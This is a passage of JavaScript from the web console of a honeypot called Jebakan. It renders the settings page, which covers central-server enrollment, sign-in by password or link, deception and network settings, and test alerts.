    fresh.replaceChildren(h("p", null, "New link ", h("code", null, location.origin + "/#token=" + r.token)), h("p", {class: "dim"}, "It works until Jebakan restarts."));
  });
  const cs = s === "central" ? (await api("state")).central : null; if (!ok()) return;
  const tok = h("textarea", {id: "tok", rows: 4, spellcheck: "false", placeholder: "jebakan1."});
  const central = () => cs.enrolled ? h("div", {class: "form"},
      h("p", null, cs.revoked ? "The server no longer accepts this honeypot. Disconnect, then enroll again with a new token." : cs.error ? cs.error + ". Events are kept here and sent when it is back." : cs.last_contact ? "Connected. Last contact " + when(cs.last_contact) + "." : "Connecting."),
      h("p", null, "Server ", h("code", null, cs.url), h("br"), "Honeypot ID ", h("code", null, cs.honeypot_id), h("br"), cs.backlog.toLocaleString() + " events waiting to be sent"),
      h("p", {class: "dim"}, cs.managed ? "The server sets the configuration (version " + cs.config_version + "), so services, deception and settings are read-only here." : "The server has not sent a configuration, so everything can still be changed here."),
      h("div", {class: "bar"}, h("button", {class: "warn", onclick: act(async () => { if (!confirm("Disconnect from the central server? It stops receiving events from this honeypot.")) return; await api("central/disconnect", "POST"); route(); toast("Disconnected"); })}, "Disconnect")))
    : h("form", {class: "form", onsubmit: async e => { e.preventDefault(); const b = e.target.querySelector("button"); b.disabled = true; try { await api("central/enroll", "POST", {token: tok.value}); toast("Connected"); route(); } catch (x) { toast(x.message, true); b.disabled = false; } }},
      h("p", null, "This honeypot runs on its own. To manage it with others, create an enrollment token on your central server and paste it here."),
      h("div", {class: "f"}, h("label", {for: "tok"}, "Enrollment token"), h("div", null, tok, h("div", {class: "help"}, "Works once. Only events from now on are sent."))), h("div", {class: "bar"}, h("button", {class: "pri"}, "Connect")));
  const test = ch => h("button", {type: "button", onclick: act(() => api("testalert", "POST", {channel: ch}), "Test alert sent")}, "Test " + ch);
  frame("settings", h("div", {class: "top"}, h("h1", null, "Settings")), h("div", {class: "split"}, h("div", {class: "side"}, T.map(([k, l]) => h("a", {href: "#/settings/" + k, "aria-current": k === s ? "true" : null}, l))),
    s === "name" ? form(c.sections.deception.filter(x => x[0] === "system_info.hostname"), c.config.deception, async v => {
      const e = Object.entries((await api("section/deception", "PUT", v)).errors || {}); dirty = false; frame.host = (await api("state")).hostname; route();
      if (e.length) throw new Error("Saved, but not everything started. " + e.map(([k, x]) => NAMES[k] + ": " + x).join(" "));
    }, "Saving restarts running services and resets every source's filesystem.") : s === "central" ? central() : s === "console" ? h("div", null, h("div", {class: "form"}, h("p", null, kind === "password" ? "You sign in with a password." : "You sign in with the link Jebakan prints when it starts. Each restart makes a new one. Set a password if you want a sign-in that stays the same."), kind === "password" ? curRow : null, n1Row, n2Row,
        h("div", {class: "bar"}, h("button", {class: "pri", onclick: usePassword}, kind === "password" ? "Change password" : "Use a password"), h("button", {onclick: useToken}, kind === "password" ? "Use a sign-in link instead" : "New sign-in link")), fresh),
      h("p", null, "Version ", h("code", null, c.version), "."), h("p", null, "This console listens on ", h("code", null, w.bind_ip + ":" + w.port), "."), h("p", {class: "dim"}, "Change that from the command line with ", h("code", null, "--web-bind"), " and ", h("code", null, "--web-port"), "."))
      : form(c.sections[s], c.config[s], v => api("section/" + s, "PUT", v).then(() => { }), s === "network" ? "Saving restarts running services." : s === "alerts" ? "Save before testing." : "", s === "alerts" ? [test("webhook"), test("email")] : null)));
}

let at_ = location.hash, skip = false;
addEventListener("hashchange", () => {
  if (skip) { skip = false; return; }
  if (dirty && !confirm("Leave without saving your changes?")) { skip = true; location.hash = at_; return; }
  at_ = location.hash; scrollTo(0, 0); route();
});
addEventListener("beforeunload", e => { if (dirty) e.preventDefault(); });
api("login").then(r => stale(r.run)).catch(() => {}).then(route);
